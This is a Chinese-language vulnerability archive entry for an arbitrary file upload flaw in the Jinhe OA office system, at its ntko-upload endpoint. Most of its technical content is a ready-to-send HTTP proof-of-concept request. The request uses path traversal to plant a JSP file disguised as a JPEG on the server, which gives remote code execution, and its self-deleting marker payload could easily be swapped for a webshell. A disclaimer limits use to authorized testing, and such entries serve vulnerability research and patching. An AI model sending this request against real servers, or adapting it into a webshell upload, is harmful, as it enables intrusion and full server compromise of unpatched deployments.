---
title: 金和OA /jc6/ntkoUpload/ntko-upload!upload.action 文件上传漏洞
cve: ''
severity: 高危
type: 文件上传,两高一弱2025
vendor: 金和
product: 金和OA
published: '2025-07-29'
poc: Public
language: http
source: https://gobysec.net/updates#Jinhe
biupoc_url: https://poc.biu.life/ti/um8OKRfZUtYzqxqg6alabc2MtbulRKALDNobgvyOBj3FMBhVe3PizrbCCLqr7uErGnLQ1HtTndoy9ixmauE6-2s34Hud3j67dMPOMn0UUFQiKDoD
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_jc6_ntko-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135409723
- https://blog.csdn.net/2301_80127209/article/details/140049021
- https://blog.csdn.net/fushuang333/article/details/135659309
- https://blog.csdn.net/weixin_43167326/article/details/135713740
- https://download.csdn.net/blog/column/12564481/135840178
- https://blog.csdn.net/jjjj1029056414/article/details/135614651
---

# 金和OA /jc6/ntkoUpload/ntko-upload!upload.action 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/um8OKRfZUtYzqxqg6alabc2MtbulRKALDNobgvyOBj3FMBhVe3PizrbCCLqr7uErGnLQ1HtTndoy9ixmauE6-2s34Hud3j67dMPOMn0UUFQiKDoD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传,两高一弱2025
- **影响产品**：金和OA
- **收录日期**：2025-07-29
- **PoC 状态**：Public

## 描述

金和OA 是一款企业办公自动化系统。该漏洞存在于 /jc6/ntkoUpload/ntko-upload!upload.action 接口，攻击者可以通过上传特制的文件，在服务器上执行任意代码，可能导致敏感信息泄露、数据篡改及服务器被完全控制。

## PoC

```http
POST /jc6/ntkoUpload/ntko-upload!upload.action HTTP/1.1
Host: {{Hostname}}
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 600
Content-Type: multipart/form-data; boundary=195f850f295ca76329b90df79ba181a7bffe4d5f06996ad0075dc8b45955
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/56.0.1334.101 Safari/537.36

--195f850f295ca76329b90df79ba181a7bffe4d5f06996ad0075dc8b45955
Content-Disposition: form-data; name="upLoadFile"; filename="hjxaf.jpg"
Content-Type: image/jpeg

<% out.print(111*222);new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
--195f850f295ca76329b90df79ba181a7bffe4d5f06996ad0075dc8b45955
Content-Disposition: form-data; name="Submit"

upload
--195f850f295ca76329b90df79ba181a7bffe4d5f06996ad0075dc8b45955
Content-Disposition: form-data; name="filename"

../../../../upload/hjxaf.jsp
--195f850f295ca76329b90df79ba181a7bffe4d5f06996ad0075dc8b45955--
```

独立文件：[`pocs/2025/2025_金和oa-jc6-ntkoupload-ntko-upload-upload-action-文件上传漏洞.http`](../../pocs/2025/2025_金和oa-jc6-ntkoupload-ntko-upload-upload-action-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Jinhe
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_jc6_ntko-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135409723
- https://blog.csdn.net/2301_80127209/article/details/140049021
- https://blog.csdn.net/fushuang333/article/details/135659309
- https://blog.csdn.net/weixin_43167326/article/details/135713740
- https://download.csdn.net/blog/column/12564481/135840178
- https://blog.csdn.net/jjjj1029056414/article/details/135614651
